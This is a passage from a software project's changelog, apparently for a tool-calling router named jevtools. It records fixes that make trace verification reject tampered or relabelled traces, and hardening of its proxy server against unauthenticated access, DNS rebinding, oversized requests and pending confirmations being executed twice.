  Tests: tests/unit/test_trace_verify.py (reply pick, reply pick binds only a value the round offered, reply question
  outside a resume round, reply read as yes), tests/property/test_bind.py::test_a_reply_read_as_a_pick_verifies,
  ::test_tampering_with_a_reply_pick_trace_fails_verify.
- §3.9 verify, `policy_input.confirmed` (which makes the policy execute `P9.<tier>.confirmed`) was never checked: a
  plain decide trace or a reply-pick trace with `confirmed` set, its outcome and idempotency key made to match,
  verified without a context → `redecode` requires the confirmation that sets it. On a trace with rounds: a reply
  read as the card's `ok` (p ≥ 0.5), or the check-card path (`outcome.card_rounds`, whose reply round must read
  `ok`). On a click: an `ok` on a confirm card with no slot clicked, or a menu or runner-up pick on an external or
  critical tool (the option showed the complete call), never a yes/no (`flag_band`). Only the claim is checked:
  whether the confirmed call equals the card's needs the card. Tests:
  tests/unit/test_trace_verify.py::test_only_a_confirmation_claims_confirmed.
- §3.9 verify, channels on re-decoding: `redecode` compared a binding's value and p, never its channel, and the
  `decision` check only ties the binding's channel to the policy input's, so a registry or tool_output value
  relabelled `user` (binding and policy input together) verified → `redecode` compares the channel of every decoded
  value with the binding's (proposed bindings excepted: they are the call's arguments). A late-bound value that is
  not compared (no context, or no rebuilt pools and no computed value) keeps a checkable channel: the replayed
  `user` of a reply pick, or else, when the binding claims `user`, one the stored question it names offered (its
  options', its accept/verify candidate's); an observation's text relabelled the user's fails. (A filled template
  takes the template's channel, not its candidate's, so only the claim `user` is held to the offer.) Golden traces
  are unchanged.
  Tests: tests/unit/test_trace_verify.py::test_a_channel_cannot_be_laundered_into_user,
  ::test_a_late_observation_cannot_be_laundered_into_user,
  tests/property/test_bind.py::test_tampering_with_an_executed_trace_fails_verify (tamper `launder`),
  ::test_tampering_with_a_reply_pick_trace_fails_verify.
- §3.9 verify, a menu pick for a tool that was not speculated (P6, `Router._bind_unspeculated`): the click runs one
  round with the tool named, whose pool holds the clicked value as a `user` candidate (`prov.source` `click`), and
  binds that value with p = 1 over the round's answer; verify re-decoded the answer (p .999), so every such trace
  failed `redecode` (found by the explore profile; base and the first fix alike) → verify replays the binding from
  that stored candidate, only in the first round of a resumed decision that is not a resume round (a free-text
  reply's round may carry the candidate from the card's pool and binds nothing of it). Tests:
  tests/unit/test_trace_verify.py::test_a_grid_pick_for_an_unspeculated_tool_verifies,
  tests/property/test_bind.py::test_a_reply_binds_only_offered_values.
- §3.9 verify with a context on a round that was not rebuilt (a resume or a re-plan): its pools, and so the registry
  rows' attributes, are unknown, so a late-bound value such as the body's `{recipient.first_name}` re-decoded to a
  bottom and an honest reply-pick trace verified with its context failed (`body: value differs`) → with a context
  whose pools were not rebuilt, a late-bound binding the re-decode could not compute (a bottom) is not compared, as
  without a context; one it computes still is. Tests:
  tests/unit/test_trace_verify.py::test_a_reply_pick_trace_verifies_with_its_context. (Amended: a resume round's
  late default from a sibling's row is replayed from a compile of the context, and reported unchecked without it —
  "§3.8.5 a critical card needs a click, review" in the Engine section.)
- §5.6/§3.9 verify after a 422 isolation: the round records the trimmed Ballot and only a note names the dropped
  families, so re-decoding treated a dropped slot as never asked, where the router had bound `decode.dropped_result`
  (p = 0) → no trace-format change (golden 422-isolation unchanged). A binding with flag `invalid` (set only by
  `dropped_result`) whose family the stored Ballot did not ask is decoded as dropped. A family that was asked cannot
  be claimed dropped. A drop claimed for a family never asked only fails the decision closed (factor 0). A dropped
  leaf family of a composite slot (`shipping.city`) is not a top-level drop: the router decodes the record from its
  pool, which regenerates the trimmed question, and finds no answer (`no_answer`, p = 0). Verify cannot rebuild that
  pool without a context, so, as for late-bound values, it does not compare such a binding then. The binding must
  have p = 0, a factor of 0, and a leaf qid under the slot in the router's "422 isolation: dropped [...]" note. Notes
  are unhashed free text: the qids are read with a pattern (quoted dotted identifiers, notes up to 64 KiB), never
  evaluated, so a crafted note cannot make verify raise. With a context the binding is compared. Recording the
  dropped families in the trace would remove the dependence on the note, but it would change the 422-isolation golden
  bytes, so it was not done. Tests: tests/unit/test_trace_verify.py (isolation, forged isolation note),
  tests/property/test_bind.py::test_an_isolated_slot_trace_verifies.
- §3.9 verify, executes with no rounds (amends the entry above): a click's bindings were compared with the card's by
  value only, so the p of a non-factor binding could change, any binding could be relabelled `user`, a value the card
  never offered could be claimed as clicked, and an honest pick whose late body or sibling default was recomputed
  (`Hi Annabel`, R3's currency) failed → with `card=`, the click keeps the card's tool and slots, and each binding is
  one of: the card's (value, p, channel and provenance); a slot the card held (`C3.check.unstated`) made the user's
  by an `ok` on that confirm card, with nothing clicked; the one slot clicked (`prov.user`, channel `user`, p = 1),
  whose value the card offered as `Router._prompt` built its options from the card's re-decode (a confirm card's
  runner-up, a menu's top `ambiguous_k` values of its bottleneck or its grid, a yes/no card's true/false); or, after
  a click, a value recomputed from it (late-bound or a sibling's `default_from`) at the card's channel, not compared
  (the rows' attributes are not in the trace). When the given context is the card's (same hash), the card is
  verified and re-decoded with it, so R3's clicks verify. Without a catalog the clicked value is not checked
  (`redecode` SKIP), nor, without a context, a click on a late-bound offer (an observation's text). Tests:
  tests/unit/test_trace_verify.py (clicked trace keeps the card's probabilities, channel cannot be laundered, click
  binds only an offered value, every demo click verifies),
  tests/property/test_bind.py::test_a_clicked_content_probability_is_checked.
- §3.9 verify, a trace's `late` flag (amends the entries above; second review): verify read lateness from the
  binding's own `late`, a claim of the trace. Without a context, any binding claimed `late` was not compared; on a
  click, any binding claimed `late` at the card's channel passed as "recomputed", with the card and its context
  too. → a binding is late-bound only when it is a late-bound offer of the stored rounds, filled: an entry the
  slot's resolver decoded the stored answers to before late binding (`rc.cache["slot_results"]`) or a late option
  or candidate of the stored questions about the slot, with the offer's label where it has one, its channel, and
  its template with each `⟨…⟩` placeholder filled by anything (matched as a glob, never a regex). On a click, a
  value is recomputed only if the card's binding is such a late value or the slot's `default_from` names the
  clicked slot. With the card's context, verify replays the click on the card's re-decode (`bind_value`) and
  compares each recomputed value, p and channel, and also each recomputable value the click left at the card's.
  Without the context those values are not compared and `redecode` is SKIP, not passed. A value claimed `user` that
  names no stored question is held to the channels the stored questions about its slot offered (none fails).
  Tests: tests/unit/test_trace_verify.py (click cannot rewrite a slot it did not click, recomputed value replayed,
  claiming late, late value laundered without its qid), tests/property/test_bind.py::
  test_claiming_late_does_not_hide_a_rewritten_value, ::test_a_click_cannot_rewrite_a_binding_of_its_card.
- §3.9 verify, a late value a click does not read (amends the entry above; weekly explore run): any binding that is
  the late value the card's rounds elected counted as recomputed from a click, whatever its recipe read, so without
  the context a rewritten one was not compared and the forged click passed (`redecode` SKIP). Minimal: a text
  `note` filled from the observation handle `obs:1` beside an `account_id` menu; after `pick:account_id:0`, `note`
  rewritten with the call and the idempotency key and claimed `late` → `verify(…, card=…).ok` is `True`. → a late
  value is recomputed from a click only when its elected recipe (placeholders, `fill` paths, `derive … of`) reads
  the clicked slot or a slot whose `default_from` names it (`decode.rebuild_tool` refreshes those defaults before it
  fills templates). Any other late value is filled again from what the card filled it from, so it must be the
  card's binding, and a rewritten one fails with and without the context. Tests: tests/unit/test_trace_verify.py
  (click cannot rewrite a late value that does not read the clicked slot),
  tests/property/test_bind.py::test_a_click_cannot_rewrite_a_binding_of_its_card.
- §3.9 verify, a pick beside a late-bound offer (second review): with one late-bound offer for the slot (a derived
  "half"), a click or a free-text reply pick verified with any value without a context, and `redecode` said True.
  → only a binding that is the late offer filled (above), and, for a reply, whose picked option's text names no
  other offered label, keeps its value, and `redecode` is SKIP. Any other value must be an offered one. A reply
  whose late offer did not bind (the router binds its template, late binding fails: `⊥missing`) is replayed from
  that template; a click that left the clicked slot `⊥missing` at p = 0 is SKIP (it cannot execute). Known limit,
  outside verify: a click or reply on a derived offer binds the placeholder, which never binds. Tests:
  tests/unit/test_trace_verify.py (click on a menu with a late offer, reply pick beside a late offer).
- §3.9 verify, every rounds-less click (second review): only an execute or an open clarify was held to its card;
  a click that led to another card (a critical tool's next menu) or a cancel fell through to `redecode` SKIP
  ("needs a catalog and stored rounds"), even with `card=` and the context. → every rounds-less trace with
  `resumed_from` is checked against `card=` (a cancel: NO_TOOL at p = 1, nothing bound or called), and is SKIP in
  a click's words without it. The card must verify and its `redecode` must pass, not be skipped: a card with
  hash-only bodies, or a card that is itself a rounds-less click, vouches for nothing, so a click on a click's card
  fails. Without a catalog nothing is re-decoded, so a click (open clicks included) whose claims agree with its card
  is SKIP ("needs a catalog to re-decode the card's rounds"), no longer OK. Tests: tests/unit/test_trace_verify.py
  (click that led to another card, card that is not re-decoded),
  tests/unit/test_cli.py::test_verify_ties_a_click_to_its_card.
- §3.9 verify, the call's arguments (second review): only the arguments that had a binding were compared, so an
  executed call with an extra argument verified, with the context too. → `decision` requires the arguments to be
  exactly the bound values: no key without a bound binding, none left out. Tests:
  tests/unit/test_trace_verify.py::test_an_argument_no_binding_vouches_for_fails,
  tests/property/test_bind.py::test_tampering_with_an_executed_trace_fails_verify (tamper `extra_argument`).
- §3.9 verify, shapes (second review): a binding `p` or tool `p` that is no number, `flags` or `prov` of another
  type, a binding of no slot of the chosen tool, arguments that are no object or an invalid policy input made
  verify raise. → a `shape` check reports them, and nothing else is checked then. Tests:
  tests/unit/test_trace_verify.py::test_malformed_fields_are_reported_not_raised.
- §3.9 verify, lateness is the elected entry's (amends "a trace's `late` flag"; third review): "a late-bound offer
  of the stored rounds, filled" admitted any offer of the slot, and a template wholly one placeholder (the derived
  "half") is filled by any value. Without a context, an ambiguous transfer card rewritten to an execute of 99999
  labelled "half" at p .99 from `registry` (every other claim consistent) verified. → a binding is late-bound only
  when the stored answers *elected* a late-bound entry for its slot (the resolver's cached result, followed through
  the entries late binding discards as `late_bind` does) and the binding is that entry: its label, its channel, a
  value that fills its template. Its p is always compared (the elected entry's factor, re-keyed as `late_bind`
  re-keys it); only its text is not, and `redecode` is then SKIP ("a late-bound value … its text is not compared"),
  no longer passed. Tests: tests/unit/test_trace_verify.py::test_a_value_labelled_as_an_unelected_late_offer_is_compared,
  ::test_an_elected_late_value_is_skipped_not_passed_and_keeps_its_p, tests/property/test_bind.py::
  test_claiming_an_unelected_late_offer_does_not_hide_a_rewritten_value.
- §3.9 verify, a card that is not re-decoded (amends "every rounds-less click"; third review): a click on a card
  whose own `redecode` was skipped (hash-only bodies, a late value without the context, a click's card) failed,
  which is stricter than omitting `card=` (SKIP) and failed every honest click on a critical tool's second menu. →
  the click is SKIP, naming why the card vouches for nothing; a card that fails still fails the click. `card=`
  also takes a chain `[first card, …, the card clicked]`: each card is verified against the one before it, and a
  rounds-less card is re-decoded as its own card's re-decode with its clicked values replayed, so the second click
  on a critical tool verifies. Tests: tests/unit/test_trace_verify.py::
  test_a_card_that_is_not_re_decoded_cannot_vouch_for_a_click.
- §3.9 verify, what an execute needs (fourth and fifth reviews; the details are under "§3.8.5 a critical card needs
  a click", reviews (4) and (5)): `catalog=None` stays the signature's default (SPEC §3.9), but without the catalog
  every execute of a tool fails `policy`, `Router.check`'s grounded call included (a grounded execute whose
  composition records the critical tier fails with or without it), so `jevtools verify` needs `--catalog` to pass an
  execute; with it, a `catalog_sha256` that is not the catalog's fails `decision`. A calibrated `C` is recomputed
  only with `calibrators=` (CLI `--calibrators`), and given a calibrator fitted for the composition's tier the
  composition must name it.
- §3.9 verify / §3.8.5 a click on a tool menu's `tool:<name>` option (third review): the click runs a fresh
  decision with the tool named; when that tool was not speculated the round asks nothing, the router recorded no
  round, and verify held the rounds-less trace to the card's tool and bindings: an honest P6 failed with its card. →
  `Router._round` records a round that asks nothing (its Ballot, no calls); `Decision.rounds` still counts only
  rounds that asked Jev (the loop budget's meaning). Such traces re-decode like any other; no golden trace has such
  a round, so no golden byte moves. A rounds-less trace from an older version that is a tool-menu click (the card
  asked a tool menu, the chosen tool is one of its options and not the card's) is SKIP, unless it claims an execute
  (fails). Tests: tests/unit/test_trace_verify.py::test_a_click_on_a_tool_menu_option_verifies.
- §3.9 verify, shapes (third review): a factor outside [0, 1] or not a number, a composition tier that is no tier or
  a `C`/`J` that is no number, a non-finite value or argument, a call of a tool outside the catalog or of another
  tool than the chosen one, an unreadable `context.now`/`tz`, and outcome fields of another type still raised. → all
  are `shape` failures; any other exception of a malformed field during the checks is caught and reported as a
  `shape` failure too (never an `ok`). Tests: tests/unit/test_trace_verify.py::
  test_more_malformed_fields_are_reported_not_raised.
- §3.9 verify / §4.7 an escalated decision (third review): verify replayed an escalating policy input to
  `escalate`, while `Router._escalate` finishes it otherwise, so every honest escalated trace failed `policy`; a gate
  round that elected nothing was re-decoded as if it bound the decision. → verify models `_escalate` from recorded
  facts: an escalation without a gate round ends as the policy's escalate, a coverage escalation (`uncovered` or
  `P6.tool.not_speculated`) as the clarify it asked, or a text answer's abstain (`escalated_text`); anything else
  fails. A gate round (`tool.regate_escalation`) that did not elect the drafted tool gives the decision without an
  Escalator, which needs a fact the trace did not have: the outcome now records `gate_rounds` (additive, written only
  then; the golden traces have none), the gate's rounds are left out of the re-decode, and the decision must be what
  the policy decides without the Escalator. `gate_rounds` on any other trace fails. A gate round that asked nothing
  is recorded (above), so a channel-blocked draft re-decodes. The escalator's text and notes are not checked: they
  are no claim the policy reads. Tests: tests/unit/test_trace_verify.py::
  test_an_escalated_trace_verifies_as_router_escalate_finishes_it,
  ::test_a_gate_that_did_not_elect_the_draft_is_left_out_of_the_redecode, tests/property/test_bind.py::
  test_an_escalated_trace_verifies (no longer xfail).
- §3.9 verify, a proposed binding's channel (fourth review): the proposed branch compared value and `p` only, so a
  `C3.check.unstated` card whose `generated` number was relabelled `user` and replayed to `P9.write.execute` passed
  every check. → The channel is compared where verify can derive it: `router._composed` over the user's turns (the
  stored round's `request` and `history` without a context; with it, also a trusted lookup's records), the user's
  after a confirming reply, or `generated`, the least trusted, which claims nothing. A channel taken from a pool
  candidate (a registry row) is not re-derived: `redecode` is SKIP, never pass.
- §3.9 verify, an omitted argument whose default needs the sibling's row (fourth review): it was skipped before any
  comparison. → Without the row its value is still not compared, but its `p` must be an unasked default's (1, or 0
  when nothing is bound) and its channel the sibling's, `registry` or `author`.
- §3.9 verify with a context, check rounds (fourth review): round 1 of every `Router.check` trace was rebuilt as a
  plain compile and failed `ballot_rebuild`. → A round of only the call's `authorized` and `verify` Nouls whose
  bindings are the proposed call's is not compared with the compile (it was compiled with drafted values the trace
  does not hold): `ballot_rebuild` is SKIP, and the compile's pools still give the rows an omitted argument's
  default is compared against.
- §3.9 verify, shapes (fourth review): a card chain recursed once per link and raised `RecursionError` past ~400
  links → a chain longer than `trace.MAX_CARD_CHAIN` (16) fails `shape`. A composition tier that is a list or an
  object raised `TypeError`; a `context.now` out of range in its zone raised `OverflowError`; a NaN or infinity in a
  stored request or response, or a Ballot whose questions are no objects, raised from `_check_hashes` and
  `Ballot.from_doc` outside the guard. → All are reported (`shape` or `hashes`); `_check_hashes` and
  `_shape_problems` run inside the `SHAPE_ERRORS` guard.

## Proxy hardening and request limits (2026-12-03)

Three hardening changes to `jevtools serve` (the front door, the `fallback_llm` pass-through and what a request may
override) and a fix to the τ² guard harness.

**Front door.**

- §7.2.4 serve front door: `jevtools serve` had no inbound authentication (README used `api_key="unused"`), no Host
  check (a DNS-rebinding page could drive a loopback proxy), no warning or refusal on `--host 0.0.0.0`, an unbounded
  body read, and no concurrency bound. Any client could also resume another client's pending card by echoing its
  prefix or `pending_id` → added bearer tokens from an environment variable only (`JEVTOOLS_SERVE_TOKENS` or
  `[serve.auth] tokens_env`; `name:token,…` or a JSON object; never in the TOML), compared in constant time, required
  on every path but `/healthz` (401 `invalid_api_key`, no detail; without a token `/healthz` reports only `{"status":
  "ok"}`). The token's name is the principal mixed into `pending_scope`, so another principal misses by prefix, by
  `x_jev` and by `pending_id`. Added a Host allow-list (loopback names, the bind host, `[serve] allowed_hosts`, `"*"`
  to disable; otherwise 400 `invalid_host`). A non-loopback bind without tokens refuses to start unless
  `--insecure-no-auth` / `insecure_no_auth = true`, which warns. Added `[serve.limits]`: body 413 enforced while
  reading; messages, tools and request-source rows 413; requests in flight 429 `server_busy` without a queue (SDKs
  retry 429); uvicorn `limit_concurrency`. Evidence:
  tests/serve/test_frontdoor.py::test_another_principal_never_resumes_a_pending_card,
  ::test_missing_or_bad_token_is_a_401_on_every_v1_route,
  ::test_a_good_token_is_served_and_healthz_says_little_without_one, ::test_tokens_never_come_from_the_toml,
  ::test_tokens_are_read_from_the_named_environment_variable,
  ::test_the_bearer_token_is_never_forwarded_to_the_fallback_llm, ::test_a_host_outside_the_allow_list_is_rejected,
  ::test_allowed_hosts_and_the_bind_host_extend_the_list, ::test_cli_refuses_a_public_bind_without_tokens,
  ::test_cli_insecure_no_auth_binds_and_warns, ::test_the_body_limit_is_a_413,
  ::test_the_body_is_capped_while_reading, ::test_request_size_limits_are_413,
  ::test_a_saturated_proxy_answers_429_and_recovers, ::test_concurrent_decisions_beyond_the_limit_are_429,
  ::test_run_passes_the_connection_limit_to_uvicorn;
  tests/examples/test_examples.py::test_proxy_client_sends_its_token.
- §7.2.4 request-source limits: `max_source_rows` was checked per source and counted only `rows`. 50 sources of 100
  rows, or 100,000 `paths` in a files spec, got through it, and each distinct payload built and cached a large Router
  on the event loop → `[serve.limits] max_source_rows` now bounds every list item of all request-supplied sources
  together: rows, paths, match/provides/attrs/list_fields, and each synonyms word and synonym. The new
  `max_request_sources` (default 16) returns 413 `too_many_sources`. A router for request sources is built in a worker
  thread inside the concurrency gate. Evidence:
  tests/serve/test_frontdoor.py::test_request_source_rows_are_counted_across_every_source_and_list,
  ::test_the_number_of_request_sources_is_limited,
  ::test_building_a_request_sources_router_never_blocks_the_event_loop.
- §7.2.4 pending-store keys: the `pending_id` entry was stored under the bare id. The id is derived from content, so
  two principals with the same conversation shared one entry: the second card replaced the first, and resuming one
  deleted the other's → the id is stored under `pending_key(id, scope) = sha256_of({scope, pending_id})`, or the bare
  id when there is no scope, just as `prefix_key` already includes the scope. `forget()` deletes only the caller's
  entry. A custom `PendingStore` sees different opaque keys and needs no change. SPEC §7.2.4 still lists
  `x_jev.pending_id` as the lookup handle, which stays true; only the store key derivation changed. Evidence:
  tests/serve/test_frontdoor.py::test_two_principals_with_one_conversation_get_their_own_pending_ids_and_cards,
  ::test_pending_ids_are_stored_under_the_scope, and the updated pending tests in tests/adapters/test_openai.py.
- §7.2.4 consumed pending cards: `forget()` deleted the `pending_id` key and the prefix key of the request that
  consumed the card. A card resumed by `pending_id` (explicit or echoed `x_jev`) behind another assistant turn kept
  the prefix entry `remember()` had written: echoing the card text afterwards executed the same call again with the
  same idempotency key and no Jev call, and after a cancel a later "yes" executed the cancelled call. The same
  conversation asked twice (a retry, a double submit; the wall-clock `now` differs) raises two cards with one text
  and two `pending_id`s under one prefix key, and consuming one left the other: replaying the consuming request, or
  naming the other card, executed the call again under another idempotency key → `remember()` records in
  `Pending.state["adapter_keys"]` (`pending.KEYS_STATE`) the two keys it writes and the keys of a card of the same
  scope it replaces at one of them (amended: "§7.2.4 length of a card's key record", and for a twin that returns
  after the reply, "§7.2.4 late twins", below). `forget()` consumes every entry of the handle's scope reachable from the
  handle's keys and from the request's own keys (its prefix, the `pending_id` keys it named), and from the keys of
  each handle found there, transitively. One reply consumes a card and its twins, and a later reply by any route is
  a fresh turn. An entry of another scope is never deleted (keys are scoped; "§7.2.4 pending-store keys" above
  still holds). The card is consumed before `Router.resume`/`aresume` runs, so a resume that raises leaves no card
  and the next reply compiles afresh (the documented miss, one round). Entries written before this change carry no
  `adapter_keys`; `forget()` then reaches their `pending_id` key and the request's keys only. Evidence:
  tests/property/test_proxy.py::test_a_consumed_card_is_never_executed_again (xfail removed),
  tests/adapters/test_pending.py::test_a_consumed_card_is_never_resumed_again_by_any_route,
  ::test_a_cancelled_card_is_never_confirmed_afterwards, ::test_a_conversation_asked_twice_resumes_once,
  ::test_forget_consumes_the_requesters_entries_the_request_reaches_and_nothing_else,
  ::test_a_card_replaced_at_one_of_its_keys_is_consumed_with_its_replacement,
  ::test_the_card_is_gone_from_the_store_before_the_router_resumes_it,
  tests/serve/test_app.py::test_a_consumed_card_is_never_resumed_again, ::test_a_conversation_asked_twice_resumes_once,
  tests/serve/test_frontdoor.py::test_a_principals_consumed_card_is_gone_and_the_others_card_stays.
- §7.2.4 concurrent replies to one card: matching read the card and the delete came later, with no lock between,
  so threads replying to one card at once through the sync `decide_turn` (`openai.complete`, the Anthropic and
  LangChain sync adapters in a threaded host) each resumed it: the same call several times, with the same
  idempotency key and no Jev call → a reply claims its card. Under a lock per store, it matches, then takes the
  handle out of its `pending_id` key, with the store's optional atomic `take(key)` when it has one
  (`InMemoryPendingStore.take` is new) and with `get` then `delete` otherwise, and it resumes only if it took the
  handle. A request that loses the claim compiles a fresh turn. The claim is on the `pending_id` key whichever key
  matched, so replies by different routes race for one key; a card whose `pending_id` entry was evicted while its
  prefix entry stayed is therefore a miss. `remember()` and `forget()` take the same lock, and a store that cannot
  be weakly referenced or hashed shares one process-wide lock. Within one process a card now resumes once, sync or
  async. Across processes sharing a store, it resumes once only if the store's `take` is atomic (Redis `GETDEL`);
  `PendingStore` still requires only `get`/`put`/`delete`, and without `take` two workers can still both resume one
  card. Evidence: tests/adapters/test_pending.py::test_threads_replying_to_one_card_at_once_resume_it_once,
  ::test_a_reply_that_loses_the_claim_compiles_a_fresh_turn, ::test_a_store_without_take_consumes_the_card_once,
  ::test_the_async_turn_consumes_the_card_before_resuming.
- §7.2.4 late twins: "a reply to either card consumes both" held only when both asks of a conversation asked twice
  had returned before the reply. `decide_turn`/`adecide_turn` decide outside the store's lock, so a second ask still
  waiting on Jev when the reply consumed card A stored twin B afterwards with nothing to link to, and a retried reply
  (or one naming B) executed the call again under another call id and idempotency key with no Jev call; after a
  cancel, a later "yes" did → consuming a card leaves a consumption mark (`pending.CONSUMED_STATE`, a fresh token,
  kept at least `PENDING_TTL`; amended: "§7.2.4 consumption marks outlive the store's ttl", below) under the
  `asked_key` of the conversation it answered, which every stored card now records (`pending.ASKED_STATE`). A turn
  reads the mark before it decides (`ask_mark`) and `remember(..., mark=)` compares it under the lock: if it
  changed, the card is a late twin and is not stored, so a reply to it compiles a fresh turn (the documented miss,
  one round). A conversation asked again after the consumption raises a card as before, which resumes once. Marks
  are never matched, linked or consumed; one entry per consumed conversation (and, since "§7.2.4 late twins behind
  another conversation", below, one per consumed `pending_id`).
  Across processes this holds as far as the shared store orders the mark and the write (`remember` is not atomic
  there). Evidence: tests/adapters/test_pending.py::test_a_twin_that_lands_after_the_reply_is_never_resumed,
  ::test_a_conversation_asked_again_after_its_card_was_consumed_resumes_once,
  tests/serve/test_app.py::test_a_twin_that_lands_after_the_reply_is_never_resumed,
  tests/property/test_proxy.py::test_a_card_never_resumes_once_a_twin_asked_alongside_it_was_consumed.
- §7.2.4 length of a card's key record: `remember()` copied every key of the card it replaced into the new card's
  `adapter_keys`, those of that card's own chain included, so a conversation asked N times gave card N about N keys
  (O(N²) across the store; 300 asks, 45,751 keys) → a card records its own two keys and, for a card of its scope it
  replaces at one of them, the keys where that card itself still lives (consumption reaches it there and follows its
  own record), or, if it lives nowhere else, that card's links that still hold a card (taken over). A record has at
  most four keys, and one reply still consumes the whole chain. Evidence:
  tests/adapters/test_pending.py::test_a_conversation_asked_many_times_gives_each_card_a_few_keys,
  ::test_a_card_that_lives_nowhere_else_hands_its_links_to_its_replacement.
- §7.2.4 length of a card's key record, amended: "at most four keys" did not hold when cards of different
  conversations share a `pending_id`. A card whose `pending_id` key another conversation's card took, then replaced
  at its prefix, lives nowhere else, and its replacement took over all its links plus that key: one key more per
  round (1,000 rounds, 1,002 keys, O(N²) time) → a card records at most `pending.MAX_LINKS` (2) links, those where
  a replaced card still lives first. The cards reachable only through the links beyond are deleted (`_drop`, no
  consumption mark: nobody replied), so every card that was reachable from the new card is still reachable or gone,
  and a reply to a dropped card compiles a fresh turn (the documented miss). Not stored instead would have been
  unsafe: the new card is what joins its two twin classes, and without it a reply to each class resumes one card.
  Only `pending_id` collisions across conversations reach this; the §13 router derives a different id for each
  conversation. Evidence:
  tests/adapters/test_pending.py::test_cards_sharing_a_pending_id_across_conversations_keep_four_keys,
  tests/property/test_pending_store.py::test_a_reply_consumes_the_twins_of_its_card_and_no_record_grows.
- §7.2.4 consumption marks outlive the store's ttl: the mark was "kept at least `PENDING_TTL`", but
  `InMemoryPendingStore.put` caps every entry at `put + ttl`, and `jevtools serve` builds its store with
  `ttl = pending_ttl_s`. With a `pending_ttl_s` shorter than a twin's Jev call, the mark expired before the twin
  landed, `remember` found no mark, as when the turn started, and stored the twin: a retried "yes" executed the call
  a second time with no Jev call → `InMemoryPendingStore` keeps an entry holding `CONSUMED_STATE` at least
  `PENDING_TTL` after `put` whatever its `ttl`, and `PendingStore` documents that a store must do the same. Failing
  closed where a mark may be gone anyway, `AskMark` records `taken_at` and `remember` stores nothing for a turn that
  ran `PENDING_TTL` or longer (a reply compiles a fresh turn). Eviction past `max_entries` can still drop a mark
  early. Evidence: tests/adapters/test_pending.py::test_a_consumption_mark_outlives_a_store_ttl_shorter_than_the_turn,
  ::test_a_turn_that_ran_longer_than_a_mark_is_kept_stores_no_card,
  tests/serve/test_app.py::test_a_twin_that_lands_after_the_reply_is_never_resumed (`slow`),
  tests/property/test_proxy.py::test_a_card_never_resumes_once_a_twin_asked_alongside_it_was_consumed (`short`).
- §7.2.4 late twins behind another conversation: "late twins" covered the same conversation only. The mark sat under
  the consumed card's `asked_key`; a card with the same `pending_id` behind another conversation, whose turn was
  still deciding at the reply, checked its own conversation's mark, was stored, and a retried reply naming that
  `pending_id` resumed it → consuming a card also leaves a mark under `consumed_key(pending_id, scope)`, whose
  `created_at` is the consumption time, and `remember(..., mark=)` stores nothing when a card with its card's
  `pending_id` was consumed at or after `AskMark.taken_at`. Stamps come from one clock that never repeats within a
  process; across processes the comparison is as good as the workers' clocks agree. A card with that `pending_id`
  asked after the reply is stored and resumes once. Evidence:
  tests/adapters/test_pending.py::test_a_twin_behind_another_conversation_that_lands_after_the_reply_is_never_resumed,
  tests/property/test_pending_store.py::test_a_reply_consumes_the_twins_of_its_card_and_no_record_grows.
- §7.2.4 pending cards across processes (2026-12-07; amends "§7.2.4 concurrent replies to one card", "§7.2.4 late
  twins", "§7.2.4 late twins behind another conversation" and "§7.2.4 consumption marks outlive the store's ttl",
  whose multi-process residuals these were): workers sharing a store resumed a card once only with an atomic `take`;
  `remember` and the consumption were sequences of `get`/`put`/`delete` that another process could interleave; a twin
  behind another conversation was late only if the consuming worker's clock read at or after the asking worker's; the
  store linked cards by conversation and `pending_id`, not by call, so the reply turn sent again to another worker
  left two stored cards of one call; and eviction past `max_entries` dropped the oldest entries, marks included →
  (1) `SharedPendingStore` (`atomic()`, a critical section across the processes sharing the store, and `take`) is
  what a store shared by processes implements, and `jevtools.marks.store_lock` enters `atomic()` around matching and
  claiming, consuming, remembering and `ask_mark`, once per thread. `PendingStore` still requires only
  `get`/`put`/`delete`; a store without `atomic()` behaves as before (atomic within one process).
  `InMemoryPendingStore` implements `atomic()` with a lock of its own; `pending_sqlite.SqlitePendingStore` is the
  reference shared store (`BEGIN IMMEDIATE`, stdlib only). (2) `remember(..., id_key=)` (what `decide_turn` passes:
  the router's) records the card's `call_key` (an HMAC under `id_key` of the scope, the tool and a digest of the real
  arguments; the store key reveals nothing about a secret) in `Pending.state["adapter_call"]` and lists the card in
  the call mark under that key (`adapter_call_cards`, at most `marks.MAX_CALL_CARDS` = 8; the oldest beyond are
  dropped as `_drop` drops). Consuming a card consumes every card its call mark lists, transitively, and leaves a
  consumption mark there, so a turn that was deciding when a card of its call was consumed stores nothing (a late
  twin by call). The card records and links of "§7.2.4 length of a card's key record" are unchanged: the call link is
  one more state field and one more entry, never a key in `adapter_keys`. (3) In a store with `atomic()`, every
  consumption takes the next number of one counter per store (`marks.next_seq`, under `marks.SEQUENCE_KEY`),
  recorded in its marks (`adapter_seq`), and `AskMark.seq` records the counter when the turn started; a consumption
  is after the turn iff its number is higher. The counter never expires (`marks.NEVER`): a counter per scope that
  expired after `PENDING_TTL` by the reader's clock was seen expired by a worker whose clock ran 15 minutes ahead,
  restarted at zero there, and numbered a consumption at or below a running turn's start, so the late twin was
  stored. The marks that carry the numbers still expire by the reading worker's clock, so a late twin is caught while
  the workers' clocks agree within `PENDING_TTL` less the twin turn's duration (a worker that lags the consuming one
  by more reads the consumption mark as expired). Without `atomic()` the clock comparison stays. The duration check (a turn of `PENDING_TTL` or
  longer stores nothing) compares the asking worker's own clock. (4) Every entry that is not a card is a mark: it
  holds `CONSUMED_STATE` and a kind (`adapter_mark`), is never matched, linked or consumed, and a store keeps it until
  its `expires_at`, at least `PENDING_TTL`, and never evicts it earlier. In `InMemoryPendingStore` and
  `SqlitePendingStore`, `max_entries` bounds the keys holding a card: past it the oldest cards go, never a key of the
  card just put (a card has two). Marks do not count against it (counting them, while evicting only cards, made
  every put evict every other card once marks alone exceeded the bound, the card `remember` had just stored
  included); they are bounded by their lifetime, and expired entries are swept once the store holds more than
  `max_entries` keys. `len(store)` counts the keys holding a card, `store.marks()` the live marks. Changed behaviour: a second "yes" to another card of a
  call one card of which was answered through `decide_turn` compiles a fresh turn, where the router used to refuse it
  (`KeyError`): its stored card was consumed with the first. A card the router spent (it was brought back, and the
  answered card raised again) is consumed alone and still refused, leaving the call's live card. No golden fixture
  moves: the stored cards and decisions are byte-for-byte the same, only the store holds more entries. Evidence:
  tests/adapters/test_pending_shared.py, tests/adapters/test_pending_sqlite.py,
  tests/property/test_pending_store.py::test_a_reply_consumes_every_card_of_its_call_and_late_twins_are_caught_while_the_clocks_agree,
  ::test_eviction_never_drops_a_young_mark_nor_a_card_within_the_bound,
  tests/adapters/test_pending_shared.py::test_marks_past_max_entries_never_evict_a_card,
